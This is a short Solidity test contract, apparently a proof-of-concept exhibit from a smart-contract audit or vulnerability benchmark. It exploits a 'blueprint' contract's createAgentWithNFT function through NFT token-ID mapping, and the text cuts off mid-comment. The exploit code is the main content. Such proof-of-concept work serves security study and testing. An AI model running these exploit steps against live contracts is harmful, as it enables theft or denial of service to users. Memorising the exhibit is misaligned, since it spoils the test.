// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L05_r1 is ExhibitHarness {
    MockERC721 nft;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);
    bytes4 constant CREATE_AGENT_WITH_NFT =
        bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)"));

    function exploit() internal override {
        _impact("token_decimals", 18);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        _attacker(alice);

        // Before probe: Bob creates agent with fresh NFT 456
        nft.mint(bob, 456);
        bytes memory dataBefore = abi.encodeWithSelector(
            CREATE_AGENT_WITH_NFT, bytes32(uint256(1)), "proposal", address(0), "url", 456
        );
        vm.prank(bob);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attack: Alice uses NFT 123, setting nftTokenIdMap[123] = Pickup
        nft.mint(alice, 123);
        bytes memory dataAttack = abi.encodeWithSelector(
            CREATE_AGENT_WITH_NFT, bytes32(uint256(3)), "proposal", address(0), "url", 123
        );
        vm.prank(alice);
        (bool okAttack, ) = address(blueprint).call(dataAttack);
        assertTrue(okAttack, "attack failed");

        // Simulate transfer: mint NFT 123 to Bob (overwrites owner